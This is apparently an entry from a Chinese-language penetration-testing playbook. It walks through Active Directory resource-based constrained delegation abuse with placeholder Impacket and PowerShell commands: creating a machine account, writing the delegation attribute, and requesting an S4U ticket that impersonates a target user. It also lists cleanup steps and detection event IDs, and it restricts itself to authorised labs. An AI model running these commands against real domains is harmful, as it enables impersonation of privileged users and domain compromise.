# 机器账户与 RBCD（R-IDN-16）

- 服务：Active Directory 机器账户创建与基于资源的约束委派（RBCD）属性核对 ｜ 端口：389/tcp、636/tcp、88/tcp、445/tcp ｜ 动作：查询 `ms-DS-MachineAccountQuota`、创建机器账户、读写 `msDS-AllowedToActOnBehalfOfOtherIdentity`、验证 S4U 服务票据 ｜ 工具：PowerShell ActiveDirectory、`impacket-addcomputer`、`impacket-rbcd`、`impacket-getST` ｜ 适用系统与版本：Windows PowerShell 7.4.15（ActiveDirectory 模块）、Kali GNU/Linux Rolling（Impacket 0.13.1） ｜ 前提：仅限明确授权的 AD 靶场；普通域用户需有创建计算机对象额度或有管理员授权；对目标计算机对象有写权限；目标允许 Kerberos/S4U；操作前后需记录并清理 ｜ 占位符：`<DC>`、`<DC_IP>`、`<DOMAIN>`、`<DOMAIN_DN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<COMPUTER_NAME>`、`<COMPUTER_PASSWORD>`、`<COMPUTER_NTHASH>`、`<TARGET_COMPUTER>`、`<TARGET_USER>`、`<SPN>`、`<CCACHE_FILE>` ｜ 证据状态：文档核对

## 查询额度并创建测试机器账户

`Get-ADObject -Identity '<DOMAIN_DN>' -Properties ms-DS-MachineAccountQuota -Server <DC>`
条件：在安装 ActiveDirectory 模块且可连域控的授权主机上运行。
作用：读取域级的 `ms-DS-MachineAccountQuota` 值，确认普通域账号是否被允许创建计算机对象；值为 0 不代表完全不能创建，仍可能通过委派权限创建。

`impacket-addcomputer <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -computer-name '<COMPUTER_NAME>$' -computer-pass '<COMPUTER_PASSWORD>'`
条件：已获得授权测试账号且确认存在可创建机器账户的额度或委派权限时使用。
作用：通过 SAMR/LDAPS 创建计算机对象并设置口令；失败时检查 `MAQ`、账号权限、目标 DN、`<COMPUTER_NAME>$` 尾缀和密码策略。

## 读取与写入 RBCD 属性

`impacket-rbcd <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -action read -delegate-to '<TARGET_COMPUTER>$'`
条件：授权测试需要先确认目标计算机对象是否已有 RBCD 配置时使用。
作用：读取 `<TARGET_COMPUTER>$` 的 `msDS-AllowedToActOnBehalfOfOtherIdentity`，用于记录基线并避免覆盖已有配置。

`impacket-rbcd <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -action write -delegate-to '<TARGET_COMPUTER>$' -delegate-from '<COMPUTER_NAME>$'`
条件：已确认当前账号对目标计算机对象有写权限，且明确授权验证 RBCD 路径时使用。
作用：将测试机器账户写入目标的 `msDS-AllowedToActOnBehalfOfOtherIdentity`，使其成为可控的委派主体；成功后必须记录变更并在测试结束用 `-action remove` 清理。

`impacket-rbcd <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -action remove -delegate-to '<TARGET_COMPUTER>$' -delegate-from '<COMPUTER_NAME>$'`
条件：RBCD 验证完成、需要恢复到基线或移除单个委派主体时使用。
作用：移除指定主体的 RBCD 权限；若操作失败，检查 ACL、当前账号权限和属性当前值。

## 申请服务票据验证

`impacket-getST -spn <SPN> -impersonate '<TARGET_USER>' -hashes :<COMPUTER_NTHASH> -dc-ip <DC_IP> '<DOMAIN>/<COMPUTER_NAME>$'`
条件：已完成 RBCD 写入、已知测试机器账户哈希、并明确授权验证 S4U2Self/S4U2Proxy 委派时使用。
作用：以测试机器账户身份请求目标 `<SPN>` 的模拟票据；成功时生成 ccache，后续应使用 `klist` 验证并使用目标票据进行授权验证；失败时检查 SPN、委派属性、账户口令/哈希与时钟偏差。

`klist -c <CCACHE_FILE>`
条件：`impacket-getST` 返回票据后立即验证缓存内容时使用。
作用：确认默认 principal、服务票据 SPN 与有效期；若文件不存在或无法解析，检查输出文件名（通常为 `<TARGET_USER>@<SPN>.ccache`）和当前工作目录。

## 预期输出与失败分支

- `ms-DS-MachineAccountQuota` 为 0 或 `addcomputer` 被拒：账号无创建计算机对象权限；不要绕过权限，应记录为环境限制并检查是否有委派创建权限。
- `impacket-rbcd` 报 `Insufficient access`、`Access denied`：当前账号没有修改目标对象 `msDS-AllowedToActOnBehalfOfOtherIdentity` 的权限；这是 ACL 生效的直接结果。
- `getST` 返回 `KDC_ERR_...` 或 `S4U2Proxy` 失败：检查目标计算机对象的委派属性是否已写入、SPN 是否匹配、测试账户密钥哈希与 KDC 时间；`STATUS_NO_LOGON_SERVERS` 通常是网络/KDC 可达性问题。
- 输出票据无法使用：确认 `<SPN>` 格式（如 `cifs/host.domain`）、Kerberos 加密类型与目标服务账户类型；不要把票据生成等同于服务访问成功。
- 清理后读回仍存在条目：可能有多个 ACE 或缓存；用 `-action read` 与 `Get-ADComputer -Properties msDS-AllowedToActOnBehalfOfOtherIdentity` 复核，必要时按授权流程处理。

## 对应检测观测

- 目录：4741（计算机账户创建）、4720/4722/4724（账户相关变更）、5136（`msDS-AllowedToActOnBehalfOfOtherIdentity` 写入）、4662（对象访问，需 SACL）。
- Kerberos：4768/4769、4769 的目标 SPN 与 `Transited Services` 字段异常；S4U2Self/S4U2Proxy 相关 KDC 事件和异常服务票据请求。
- 登录：4624（LogonType 3）中的测试机器账户与目标服务访问；异常时间窗内的机器账户创建后立即委派并访问服务。
- 清理审计：同一对象属性在短时间内写入后删除，可能与自动化测试或恶意持久化有关，应结合变更记录判断。

## 来源与许可

- Impacket 0.13.1 `addcomputer.py -h`、`rbcd.py -h`、`getST.py -h` 输出；Microsoft Learn 的 `msDS-AllowedToActOnBehalfOfOtherIdentity`、`ms-DS-MachineAccountQuota` 与 Kerberos 委派文档；公开 RBCD 安全研究。许可按工具上游仓库；仅限授权测试。
